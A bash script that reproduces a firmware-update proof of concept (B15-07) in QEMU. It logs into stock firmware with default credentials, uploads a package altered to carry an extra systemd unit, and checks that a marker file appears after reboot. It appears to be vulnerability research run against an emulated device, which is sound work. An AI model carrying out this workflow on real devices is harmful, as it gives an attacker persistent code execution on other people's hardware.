#!/usr/bin/env bash
# End-to-end reproduction of the B15-07 PoC in QEMU (about 20 minutes with TCG: the vendor
# updater's dosfsck alone takes ~8.5 minutes in the emulated device).
#
#   reproduce.sh <USR3513-0153-1640326108.zip> <work_dir> <evidence_out_dir>
#
# <work_dir> must not exist / be empty: it receives the extracted package, the crafted
# package and the disposable SD card image (about 2 GiB). Nothing touches the vendor zip.
# Needs: qemu-system-i386, debugfs, 7z, cpio, curl-free (Python 3 stdlib only).
# Only the QEMU process started by run_vm.sh is used (one VM at a time).
set -euo pipefail
export PATH=$HOME/.conda/envs/iotverify/bin:$PATH
HERE=$(cd "$(dirname "$0")" && pwd)
POC=$(dirname "$HERE")
FW=$(realpath "$1")
W=$2; OUT=$3
[ ! -e "$W/pkg" ] || { echo "work dir already used: $W" >&2; exit 1; }
mkdir -p "$W/pkg" "$OUT"
W=$(cd "$W" && pwd); OUT=$(cd "$OUT" && pwd)
PY=$HOME/.conda/envs/iotverify/bin/python

echo "== 1. unpack the vendor package"
$PY -I "$HERE/unzip_fw.py" "$FW" "$W/pkg" | tee "$OUT/unzip_fw.txt"
echo "== 2. build the crafted package (vendor package + one systemd unit in the ext3 image)"
$PY -I "$POC/build_poc_fw.py" "$FW" "$POC/b1507-poc-marker.service" "$W/build" "$W/poc_fw.zip" \
  | tee "$OUT/build_poc_fw.txt"
echo "== 3. stage 1: boot stock firmware, default-credential login, upload, vendor updater reboots"
bash "$HERE/run_vm.sh" stage1 "$W" "$W/run1" 2>&1 | tee "$OUT/stage1_driver.log"
cp "$W/run1/http_poc.txt" "$OUT/stage1_http_poc.txt"
echo "== 4. read the updated SD card"
$PY -I "$HERE/extract_sd.py" "$W/sd-fat.img" "$W/run1" "$W/sd-after" | tee "$OUT/stage1_extract.log"
echo "== 5. stage 2: first boot of the updated card"
bash "$HERE/run_vm.sh" stage2 "$W" "$W/run2" 2>&1 | tee "$OUT/stage2_driver.log"
$PY -I "$HERE/extract_sd.py" "$W/sd-fat.img" "$W/run2" | tee "$OUT/stage2_extract.log"
echo "== done. console logs: $W/run1/console.clean.log, $W/run2/console.clean.log; marker: $W/run2/sd/POC_MARKER.txt"
